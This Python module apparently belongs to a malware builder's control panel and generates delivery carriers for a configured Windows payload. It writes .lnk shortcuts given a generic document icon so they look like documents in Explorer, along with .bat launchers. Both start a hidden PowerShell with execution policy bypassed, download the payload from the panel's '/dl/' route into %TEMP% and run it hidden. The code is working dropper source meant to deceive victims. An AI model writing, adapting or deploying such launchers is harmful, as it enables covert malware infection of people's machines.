"""Delivery carriers for a configured payload: raw exe, .lnk, or .bat.

The payload itself is always the same configured PE built by
``bot.services.builder``; a carrier only decides what file the operator gets
in the chat. ``exe`` ships the PE directly. ``lnk`` and ``bat`` are small
launchers that fetch that same PE back from the panel's ``/dl/<build_id>``
route and start it hidden, so the carrier stays tiny and the payload still
carries its baked-in config and icon.
"""
from __future__ import annotations

import os
from datetime import datetime
from pathlib import Path

FORMATS: tuple[str, ...] = ("exe", "lnk", "bat")
SUFFIXES: dict[str, str] = {"exe": ".exe", "lnk": ".lnk", "bat": ".bat"}

# A shortcut whose target is a shell32 icon (index 70 is the generic document)
# looks like a document in Explorer without depending on any file the victim
# would have to have next to the shortcut.
LNK_ICON_FILE = r"%SystemRoot%\System32\shell32.dll"
LNK_ICON_INDEX = 70


def normalize_format(value: str | None) -> str:
    value = (value or "").strip().lower()
    return value if value in FORMATS else "exe"


def artifact_path(exe_path: Path, fmt: str) -> Path:
    fmt = normalize_format(fmt)
    return exe_path.with_suffix(SUFFIXES[fmt])


def download_url(endpoint: str, build_id: str) -> str:
    endpoint = (endpoint or "").rstrip("/")
    return f"{endpoint}/dl/{build_id}" if endpoint else ""


def create_lnk(
    exe_path: Path,
    out_path: Path,
    description: str = "",
    download_url: str = "",
) -> bool:
    """Writes a Windows .lnk entirely in Python, so a Linux host works too.

    With a download URL the shortcut starts a hidden PowerShell that fetches
    the built PE from ``/dl/<build_id>`` and runs it; without one it targets
    the local exe path (a force-build against a dead address).
    """
    if not exe_path.is_file():
        return False
    try:
        import pylnk3
    except ImportError:
        return False

    try:
        if download_url:
            target = r"C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe"
            script = (
                f"$u='{download_url}';"
                f"$p=Join-Path $env:TEMP '{exe_path.stem}.exe';"
                "Invoke-WebRequest -UseBasicParsing -Uri $u -OutFile $p;"
                "Start-Process -FilePath $p -WindowStyle Hidden"
            )
            arguments = (
                "-NoProfile -ExecutionPolicy Bypass -WindowStyle Hidden "
                f'-Command "{script}"'
            )
        else:
            target = str(exe_path.resolve())
            arguments = ""

        link = pylnk3.for_file(
            target,
            arguments=arguments or None,
            description=description or None,
            icon_file=LNK_ICON_FILE,
            icon_index=LNK_ICON_INDEX,
            window_mode=pylnk3.WINDOW_MINIMIZED,
        )
        # pylnk3.for_file stats the target on the current host to decide which
        # IDList segments are folders. On a Linux panel the Windows target does
        # not exist, so every segment (even C:\Windows) gets marked as a file
        # and Explorer silently refuses to open the shortcut. Rebuild the
        # IDList with explicit folder/file types for the target path.
        levels = list(pylnk3.path_levels(target))
        elements = [
            pylnk3.RootEntry(pylnk3.ROOT_MY_COMPUTER),
            pylnk3.DriveEntry(levels[0]),
        ]
        now = datetime.now()
        for index, level in enumerate(levels[1:]):
            entry = pylnk3.PathSegmentEntry()
            entry.type = (
                pylnk3.TYPE_FILE
                if index == len(levels) - 2
                else pylnk3.TYPE_FOLDER
            )
            entry.file_size = 0
            entry.modified = now
            entry.created = now
            entry.accessed = now
            entry.short_name = level.rsplit("\\", 1)[-1]
            entry.full_name = entry.short_name
            elements.append(entry)
        link.shell_item_id_list.items = elements
        out_path.parent.mkdir(parents=True, exist_ok=True)
        link.save(str(out_path))
    except Exception:
        out_path.unlink(missing_ok=True)
        return False
    return out_path.is_file()


def create_bat(
    exe_path: Path,
    out_path: Path,
    download_url: str = "",
) -> Path:
    """Writes a CRLF batch launcher for the built PE.

    The download path goes through a hidden PowerShell (the same command the
    shortcut uses); without an address it starts the local PE. The batch is
    encoded for cmd.exe on Windows hosts and UTF-8 elsewhere.
    """
    if download_url:
        script = (
            "@echo off\r\n"
            "setlocal\r\n"
            f'set "U={download_url}"\r\n'
            f'set "P=%TEMP%\\{exe_path.stem}.exe"\r\n'
            "powershell -NoProfile -ExecutionPolicy Bypass -WindowStyle Hidden "
            "-Command \"try { Invoke-WebRequest -UseBasicParsing -Uri $env:U "
            "-OutFile $env:P -ErrorAction Stop; "
            "Start-Process -FilePath $env:P -WindowStyle Hidden } catch {}\"\r\n"
            "exit /b 0\r\n"
        )
    else:
        local = str(exe_path.resolve())
        script = (
            "@echo off\r\n"
            "setlocal\r\n"
            f'start "" "{local}"\r\n'
            "exit /b 0\r\n"
        )

    try:
        data = script.encode("mbcs" if os.name == "nt" else "utf-8")
    except LookupError:
        data = script.encode("utf-8")
    out_path.parent.mkdir(parents=True, exist_ok=True)
    out_path.write_bytes(data)
    return out_path
